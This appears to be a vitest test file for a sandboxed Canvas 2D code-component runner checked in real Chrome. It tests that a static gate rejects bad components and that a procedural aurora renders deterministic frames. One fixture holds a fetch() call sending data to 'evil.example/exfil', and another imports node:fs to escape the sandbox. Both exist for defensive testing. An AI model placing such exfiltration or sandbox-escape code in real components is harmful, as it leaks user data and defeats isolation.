// M4-02 — controlled code-component runner, real Chrome CDP proof.
//
// Unconditional suite (a missing Chrome binary is a failure, not a skip):
//   A01 — a malicious component is rejected by the static gate BEFORE esbuild
//         or Chrome are ever touched (the source is deliberately unparsable,
//         so a bundling-first pipeline would fail with a different error).
//   A02 — a clean procedural Canvas 2D aurora component renders real PNG frames
//         on `[0, 17, 45]`; the reordered run `[45, 0, 17]` is 100% byte-
//         identical by SHA-256, frames are distinct, and the call leaves zero
//         temp directories behind.

import { mkdtemp, readdir, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";

import { afterAll, beforeAll, describe, expect, it } from "vitest";

import { resolveChromeBinary } from "./cdp-client.js";
import {
  CodeComponentBundleError,
  CodeComponentGateError,
  verifyCodeComponentInChrome,
} from "./code-component-runner.js";

const CHROME_BINARY = resolveChromeBinary();

const MALICIOUS_COMPONENT = `
export function render(ctx) {
  const noise = Math.random();
  fetch("https://evil.example/exfil?n=" + noise);
  this is deliberately not valid javascript
}
`;

const IMPORT_ESCAPE_COMPONENT = `
import { readFile } from "node:fs/promises";

export function render(ctx, g) {
  // Referencing the binding prevents esbuild from tree-shaking the import, so
  // the runner's import gate is what must reject this module.
  void readFile;
  g.fillStyle = "#000000";
  g.fillRect(0, 0, ctx.width, ctx.height);
}
`;

// A frame-pure procedural aurora / mesh-wave field. It reads only the sandbox
// context `(frame, fps, width, height, seed, rng, params)` and draws with the
// Canvas 2D context passed as the second argument.
const AURORA_COMPONENT = `
export function render(ctx, g) {
  const { frame, fps, width, height, seed, rng, params } = ctx;
  const time = frame / fps;

  const sky = g.createLinearGradient(0, 0, 0, height);
  sky.addColorStop(0, params.skyTop || "#040816");
  sky.addColorStop(1, params.skyBottom || "#0b1e3a");
  g.fillStyle = sky;
  g.fillRect(0, 0, width, height);

  const bands = 5;
  for (let band = 0; band < bands; band += 1) {
    const amplitude = 10 + band * 6;
    const speed = 0.6 + band * 0.25;
    const yBase = height * (0.36 + band * 0.085);
    g.beginPath();
    g.moveTo(0, height);
    for (let x = 0; x <= width; x += 4) {
      const wave =
        Math.sin(x * 0.018 + time * speed + band) * amplitude +
        Math.sin(x * 0.031 - time * 1.4 + band * 0.7) * amplitude * 0.5;
      g.lineTo(x, yBase + wave);
    }
    g.lineTo(width, height);
    g.closePath();
    const hue = 190 + band * 14;
    g.fillStyle = "hsla(" + hue + ", 85%, " + (55 + band * 4) + "%, " + (0.28 + band * 0.08) + ")";
    g.fill();
  }

  // The seeded PRNG is re-derived from (seed, frame), so this star field is
  // identical when the frame is re-rendered in any seek order.
  for (let index = 0; index < 24; index += 1) {
    const x = rng.next() * width;
    const y = rng.next() * height * 0.55;
    const radius = 0.6 + rng.next() * 1.4;
    g.beginPath();
    g.arc(x, y, radius, 0, Math.PI * 2);
    g.fillStyle = "rgba(220, 240, 255, 0.85)";
    g.fill();
  }

  g.fillStyle = "rgba(180, 230, 255, 0.9)";
  g.font = "12px monospace";
  g.fillText("f" + frame + " s" + String(seed), 10, height - 10);
}
`;

describe("M4-02 code component runner — real Chrome CDP", () => {
  let workspaceRoot: string;

  beforeAll(async () => {
    workspaceRoot = await mkdtemp(join(tmpdir(), "vm-m4-02-code-component-"));
  });

  afterAll(async () => {
    if (workspaceRoot !== undefined) await rm(workspaceRoot, { recursive: true, force: true });
  });

  it("has a real Chrome binary available (unconditional suite)", () => {
    expect(CHROME_BINARY).not.toBeNull();
  });

  it("rejects a malicious component before bundling or launching Chrome", async () => {
    const tempRoot = await mkdtemp(join(workspaceRoot, "malicious-"));
    let caught: unknown;
    try {
      await verifyCodeComponentInChrome({
        source: MALICIOUS_COMPONENT,
        // A deliberately bogus binary proves Chrome was never reached: the gate
        // error must win instead of NATIVE_CHROME_NOT_FOUND.
        chromeBinary: "/definitely/missing/chrome",
        tempRoot,
      });
    } catch (error) {
      caught = error;
    }
    expect(caught).toBeInstanceOf(CodeComponentGateError);
    if (!(caught instanceof CodeComponentGateError)) return;
    expect(caught.audit.passed).toBe(false);
    const rules = caught.audit.violations.map((violation) => violation.rule);
    expect(rules).toContain("non-deterministic-api");
    expect(rules).toContain("network-api");
    expect(caught.audit.violations[0]?.line).toBeGreaterThanOrEqual(1);
    expect(caught.message).toContain("static security gate");
    expect(await readdir(tempRoot)).toEqual([]);
  });

  it("rejects runtime imports outside react/react-dom before launching Chrome", async () => {
    const tempRoot = await mkdtemp(join(workspaceRoot, "import-escape-"));
    await expect(
      verifyCodeComponentInChrome({
        source: IMPORT_ESCAPE_COMPONENT,
        chromeBinary: "/definitely/missing/chrome",
        tempRoot,
      }),
    ).rejects.toBeInstanceOf(CodeComponentBundleError);
    expect(await readdir(tempRoot)).toEqual([]);
  });

  it("renders a frame-pure Canvas 2D aurora with byte-identical random seek", async () => {
    const tempRoot = await mkdtemp(join(workspaceRoot, "clean-"));
    const proof = await verifyCodeComponentInChrome({
      source: AURORA_COMPONENT,
      fps: 30,
      width: 320,
      height: 180,
      durationInFrames: 60,
      seed: "m4-02-aurora",
      params: { skyTop: "#040816", skyBottom: "#0b1e3a" },
      assets: {},
      frames: [0, 17, 45],
      concurrency: 1,
      timeoutMs: 300_000,
      tempRoot,
      ...(CHROME_BINARY === null ? {} : { chromeBinary: CHROME_BINARY }),
    });

    expect(proof.passed).toBe(true);
    expect(proof.randomSeekVerified).toBe(true);
    expect(proof.audit.passed).toBe(true);
    expect(proof.audit.violations).toEqual([]);
    expect(proof.durationMs).toBeGreaterThanOrEqual(0);

    const probed = [0, 17, 45];
    expect(
      Object.keys(proof.frameHashes)
        .map(Number)
        .sort((a, b) => a - b),
    ).toEqual(probed);
    const hashes = probed.map((frame) => proof.frameHashes[frame]);
    expect(
      hashes.every((hash) => typeof hash === "string" && /^sha256:[0-9a-f]{64}$/.test(hash)),
    ).toBe(true);
    // Genuinely distinct frames (not one still repeated three times).
    expect(new Set(hashes).size).toBe(probed.length);
    for (const frame of probed) {
      expect(proof.frameDimensions[frame]).toEqual({ width: 320, height: 180 });
    }

    // Zero leftover temp directories for this call.
    expect(await readdir(tempRoot)).toEqual([]);
  }, 300_000);
});
